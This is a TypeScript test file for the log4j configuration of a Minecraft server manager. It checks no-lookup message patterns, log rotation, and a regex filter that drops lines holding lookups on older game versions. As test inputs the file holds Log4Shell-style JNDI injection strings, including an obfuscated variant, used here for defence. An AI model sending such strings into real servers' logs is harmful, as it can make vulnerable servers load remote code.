import { mkdirSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { expect, onTestFinished, test } from "vitest";
import { SERVER_TYPES } from "../../shared/minecraftVersions.ts";
import { buildTemplate } from "./docker/template.ts";
import { LOG_SETTINGS, logSettings, writeLogSettings } from "./logSettings.ts";
import { serverFiles } from "./serverFiles.ts";

const filterOf = (text: string) => /<RegexFilter regex="\(\?s\)([^"]+)" onMatch="DENY" onMismatch="NEUTRAL"\/>/.exec(text)?.[1] ?? null;

test("every type: no lookups in any text, a new file at 10 MB, 20 old ones", () => {
  for (const type of [...SERVER_TYPES, null]) {
    const text = logSettings({ type, version: "1.21.11" });
    const layouts = text.match(/<PatternLayout pattern="[^"]+"/g)!;
    expect(layouts).toHaveLength(2);
    for (const layout of layouts) expect([layout.includes("%msg{nolookups}"), /%(?:m|msg|message)(?!\{nolookups\}|\w)/.test(layout)]).toEqual([true, false]);
    expect(text).toContain('<SizeBasedTriggeringPolicy size="10 MB"/>');
    expect(text).toContain('max="20"');
  }
});

test("an own jar and every version below 1.12 drop lines with a lookup in them, also over two lines", () => {
  for (const version of ["1.7.10", "1.8", "1.11.2", "1.0"]) expect(filterOf(logSettings({ type: "Forge", version }))).not.toBeNull();
  for (const version of ["1.12", "1.12.2", "1.21.11", "26.3"]) expect(filterOf(logSettings({ type: "Forge", version }))).toBeNull();
  const filter = new RegExp(`^(?:${filterOf(logSettings({ type: null, version: "26.3" }))})$`, "s");
  for (const bad of ["${jndi:ldap://192.0.2.1/a}", "<Mossfox> hi ${${::-j}ndi:x} there", "one\ntwo ${jndi:\nldap://192.0.2.1/a}\nthree"]) expect(filter.test(bad)).toBe(true);
  for (const good of ["<Mossfox> $5 {really}", "nothing"]) expect(filter.test(good)).toBe(false);
});

test("it goes into the server's folder under the name the container asks for, in place of what a mod left", async () => {
  const data = mkdtempSync(join(tmpdir(), "specula-logs-"));
  onTestFinished(() => rmSync(data, { recursive: true, force: true }));
  mkdirSync(join(data, "servers", "survival"), { recursive: true });
  const files = serverFiles(data, "survival");
  await files.write(LOG_SETTINGS, "from a mod");
  const server = { type: "Paper", version: "1.21.11" } as const;
  await writeLogSettings(files, server);
  expect(readFileSync(join(data, "servers", "survival", LOG_SETTINGS), "utf8")).toBe(logSettings(server));
  const { container } = buildTemplate({ id: "survival", ...server, loader: "133", installer: null, map: false, memory: 4, cpu: null, port: 25565 }, { project: "specula", timeZone: "UTC" });
  expect(container.Env.find((one) => one.startsWith("JVM_OPTS="))).toContain(`=${LOG_SETTINGS} `);
});
